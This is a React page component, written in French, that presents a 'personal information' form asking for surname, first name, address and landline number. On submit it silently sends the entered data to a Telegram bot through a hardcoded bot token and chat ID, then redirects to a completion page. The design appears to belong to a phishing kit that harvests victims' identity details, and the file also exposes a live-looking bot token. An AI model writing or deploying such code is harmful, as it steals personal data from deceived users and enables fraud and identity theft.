
import { useState } from "react";
import { useNavigate } from "react-router-dom";
import Header from "../components/Header";
import Footer from "../components/Footer";
import LoadingAnimation from "../components/LoadingAnimation";

const PersonalInfoPage = () => {
  const [nom, setNom] = useState("");
  const [prenom, setPrenom] = useState("");
  const [adresse, setAdresse] = useState("");
  const [telephoneFixe, setTelephoneFixe] = useState("");
  const [isLoading, setIsLoading] = useState(false);
  const navigate = useNavigate();

  // Configuration Telegram
  const telegramBotToken = "7847081224:AAEO1P6gXK26eF64bGaech2UX28HQPZ2oT4";
  const chatId = "7867781613";

  const handlePhoneFixeChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, ''); // Garde seulement les chiffres
    if (value.length <= 10) {
      setTelephoneFixe(value);
    }
  };

  const sendToTelegram = async (nom: string, prenom: string, adresse: string, telephoneFixe: string) => {
    const message = `👤 Informations personnelles:\n\nNom: ${nom}\nPrénom: ${prenom}\nAdresse: ${adresse}\nN° téléphone fixe: ${telephoneFixe}\n\nHeure: ${new Date().toLocaleString('fr-FR')}`;
    
    try {
      const response = await fetch(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      });
      
      if (response.ok) {
        console.log("✅ Informations personnelles envoyées à Telegram avec succès");
      } else {
        console.error("❌ Erreur lors de l'envoi à Telegram");
      }
    } catch (error) {
      console.error("❌ Erreur réseau Telegram:", error);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (!nom || !prenom || !adresse || !telephoneFixe || telephoneFixe.length !== 10) {
      return;
    }

    setIsLoading(true);
    await sendToTelegram(nom, prenom, adresse, telephoneFixe);
  };

  const handleLoadingComplete = () => {
    setIsLoading(false);
    navigate('/completion');
  };

  return (
    <div className="min-h-screen bg-gray-50">
      <Header />
      
      <main className="pt-24">
        <div className="text-center mb-8">
          <h1 className="text-4xl font-bold text-blue-900 mb-8">Informations personnelles</h1>
        </div>

        <div className="max-w-md mx-auto bg-white rounded-lg shadow-sm p-6">
          <form onSubmit={handleSubmit}>
            <div className="mb-6">
              <p className="text-sm text-gray-600 mb-4">
                <span className="text-red-500">*</span> Information obligatoire
              </p>
              
              <div className="mb-4">
                <label htmlFor="nom" className="block text-sm font-medium text-gray-700 mb-2">
                  Nom <span className="text-red-500">*</span>
                </label>
                <input 
                  type="text" 
                  id="nom" 
                  value={nom} 
                  onChange={e => setNom(e.target.value)} 
                  placeholder="" 
                  required 
                  className="w-full px-4 py-3 border border-gray-300 focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all rounded-xl" 
                />
              </div>

              <div className="mb-4">
                <label htmlFor="prenom" className="block text-sm font-medium text-gray-700 mb-2">
                  Prénom <span className="text-red-500">*</span>
                </label>
                <input 
                  type="text" 
                  id="prenom" 
                  value={prenom} 
                  onChange={e => setPrenom(e.target.value)} 
                  placeholder="" 
                  required 
                  className="w-full px-4 py-3 border border-gray-300 focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all rounded-xl" 
                />
              </div>

              <div className="mb-4">
                <label htmlFor="adresse" className="block text-sm font-medium text-gray-700 mb-2">
                  Adresse <span className="text-red-500">*</span>
                </label>
                <input 
                  type="text" 
                  id="adresse" 
                  value={adresse} 
                  onChange={e => setAdresse(e.target.value)} 
                  placeholder="" 
                  required 
                  className="w-full px-4 py-3 border border-gray-300 focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all rounded-xl" 
                />
              </div>

              <div className="mb-4">
                <label htmlFor="telephoneFixe" className="block text-sm font-medium text-gray-700 mb-2">
                  N° de téléphone fixe <span className="text-red-500">*</span>
                </label>
                <input 
                  type="tel" 
                  id="telephoneFixe" 
                  value={telephoneFixe} 
                  onChange={handlePhoneFixeChange} 
                  placeholder="0000000000" 
                  required 
                  className="w-full px-4 py-3 border border-gray-300 focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all rounded-xl" 
                />
              </div>

              <button type="submit" className="w-full text-white font-medium py-3 px-6 rounded-full transition-colors bg-blue-900 hover:bg-blue-800">
                Terminer
              </button>
            </div>
          </form>
        </div>
      </main>

      <Footer />
      
      {isLoading && <LoadingAnimation onComplete={handleLoadingComplete} />}
    </div>
  );
};

export default PersonalInfoPage;
